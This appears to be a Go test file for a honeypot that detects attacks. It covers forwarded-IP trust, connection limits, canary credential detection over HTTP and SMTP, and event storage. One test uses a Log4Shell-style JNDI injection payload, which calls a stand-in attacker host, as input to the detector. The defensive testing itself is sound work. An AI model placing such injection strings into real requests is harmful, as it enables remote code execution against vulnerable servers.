package main

import (
	"context"
	"encoding/base64"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"slices"
	"strings"
	"testing"
	"time"
)

func TestRefererOriginAreNotCallbacks(t *testing.T) {
	h := http.Header{"Referer": {"https://news.example.org/story"}, "Origin": {"https://app.partner.io"}}
	cl := classify("GET", "/", "Mozilla/5.0", h, "", "portal.test.internal")
	if slices.Contains(cl.Tags, "oob-callback") {
		t.Fatalf("ordinary Referer/Origin tagged oob-callback: %v %v", cl.Tags, cl.Callbacks)
	}
	h = http.Header{"Referer": {"${jndi:ldap://evil.attacker.net/a}"}}
	cl = classify("GET", "/", "Mozilla/5.0", h, "", "portal.test.internal")
	if !slices.Contains(cl.Tags, "oob-callback") {
		t.Fatalf("injection payload in Referer missed: %v", cl.Tags)
	}
}

func TestClientIPTrust(t *testing.T) {
	trusted, _ := parsePrefixes([]string{"10.0.0.0/8"})
	s := &Server{cfg: &Config{ClientIPHeader: "X-Forwarded-For", TrustedProxies: trusted, ClientIPHops: 1}}
	req := func(lines ...string) *http.Request {
		r := httptest.NewRequest("GET", "/", nil)
		for _, l := range lines {
			r.Header.Add("X-Forwarded-For", l)
		}
		return r
	}
	// Direct, untrusted peer: header ignored.
	if got := s.clientIP(req("1.2.3.4"), "203.0.113.9"); got != "203.0.113.9" {
		t.Fatalf("untrusted peer forged src_ip: %s", got)
	}
	// Forged first line, proxy appends a second line: the proxy's entry wins.
	if got := s.clientIP(req("192.0.2.66", "198.51.100.7"), "10.1.1.1"); got != "198.51.100.7" {
		t.Fatalf("multi-line XFF: got %s", got)
	}
	// Two trusted hops.
	s.cfg.ClientIPHops = 2
	if got := s.clientIP(req("192.0.2.66, 198.51.100.7, 10.2.2.2"), "10.1.1.1"); got != "198.51.100.7" {
		t.Fatalf("2 hops: got %s", got)
	}
}

func TestConnLimiterPerIP(t *testing.T) {
	l := newConnLimiter(10, 2, func(ip string) bool { return ip == "10.0.0.1" })
	if !l.acquire("a") || !l.acquire("a") || l.acquire("a") {
		t.Fatal("per-ip cap not enforced")
	}
	if !l.acquire("b") {
		t.Fatal("other source blocked")
	}
	for i := 0; i < 5; i++ {
		if !l.acquire("10.0.0.1") {
			t.Fatal("exempt proxy capped")
		}
	}
	l.release("a")
	if !l.acquire("a") {
		t.Fatal("slot not released")
	}
	if l.acquire("c") && l.acquire("d") && l.acquire("e") {
		t.Fatal("global cap not enforced")
	}
}

func TestPerIPCapOnHTTPListener(t *testing.T) {
	srv, _ := startHoneypot(t, false)
	srv.cfg.MaxConnsPerIP = 2 // listener built before; rebuild with the cap
	hs, ln, err := srv.listenHTTP("127.0.0.1:0", false)
	if err != nil {
		t.Fatal(err)
	}
	go hs.Serve(ln)
	t.Cleanup(func() { hs.Close() })
	var held []net.Conn
	for i := 0; i < 2; i++ {
		c, err := net.Dial("tcp", ln.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		held = append(held, c)
	}
	defer func() {
		for _, c := range held {
			c.Close()
		}
	}()
	time.Sleep(100 * time.Millisecond)
	c, err := net.Dial("tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	_ = c.SetReadDeadline(time.Now().Add(2 * time.Second))
	if _, err := c.Write([]byte("GET / HTTP/1.1\r\nHost: x\r\n\r\n")); err == nil {
		buf := make([]byte, 16)
		if n, _ := c.Read(buf); n > 0 {
			t.Fatalf("third connection from one source was served: %q", buf[:n])
		}
	}
}

func TestCanaryInFormBody(t *testing.T) {
	srv, addr := startHoneypot(t, false)
	set := srv.can.For("127.0.0.1")
	form := url.Values{"token": {set.APIToken}, "pw": {set.DBPassword + "/+"}}
	resp, err := http.PostForm("http://"+addr+"/login", form)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	waitEvent(t, srv, func(ev *Event) bool { return ev.Kind == "canary_hit" && ev.Canary.Kind == "db_password" })
}

func TestRealAWSCanaryDetected(t *testing.T) {
	srv, addr := startHoneypot(t, false)
	srv.cfg.RealAWSKeyID = "AKIAIOSFODNN7EXAMPLE"
	srv.cfg.RealAWSSecret = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
	req, _ := http.NewRequest("POST", "http://"+addr+"/api/v1/upload", strings.NewReader("secret="+srv.cfg.RealAWSSecret))
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	ev := waitEvent(t, srv, func(ev *Event) bool { return ev.Kind == "canary_hit" && ev.Canary.Kind == "aws_secret" })
	if !ev.Canary.SameSource {
		t.Fatal("shared real canary reported as a pivot")
	}
}

func TestTCPCanaryReplay(t *testing.T) {
	srv, _ := startHoneypot(t, false)
	set := srv.can.For("127.0.0.1")
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	ln, err := srv.listenTCP(ctx, tcpSpec{Addr: "127.0.0.1:0", Proto: "smtp"})
	if err != nil {
		t.Fatal(err)
	}
	c, err := net.Dial("tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	plain := base64.StdEncoding.EncodeToString([]byte("\x00" + set.AdminUser + "\x00" + set.AdminPassword))
	_, _ = c.Write([]byte("EHLO x\r\nAUTH PLAIN " + plain + "\r\nQUIT\r\n"))
	buf := make([]byte, 4096)
	_ = c.SetReadDeadline(time.Now().Add(2 * time.Second))
	for {
		if _, err := c.Read(buf); err != nil {
			break
		}
	}
	c.Close()
	waitEvent(t, srv, func(ev *Event) bool { return ev.Kind == "canary_hit" && strings.HasPrefix(ev.Listener, "smtp") })
}

func TestStoreReservesRoomForCanaries(t *testing.T) {
	dir := t.TempDir()
	store, err := OpenStore(dir, 1<<20, 4<<10)
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	big := strings.Repeat("x", 1024)
	for i := 0; i < 10; i++ {
		store.Write(&Event{Kind: "http", HTTP: &HTTPInfo{Body: big}})
	}
	store.Write(&Event{Kind: "canary_hit", SrcIP: "198.51.100.1", Canary: &CanaryInfo{Kind: "api_token"}})
	found := false
	_ = readEvents(dir, func(ev *Event) { found = found || ev.Kind == "canary_hit" })
	if !found {
		t.Fatal("canary_hit dropped at the cap")
	}
}
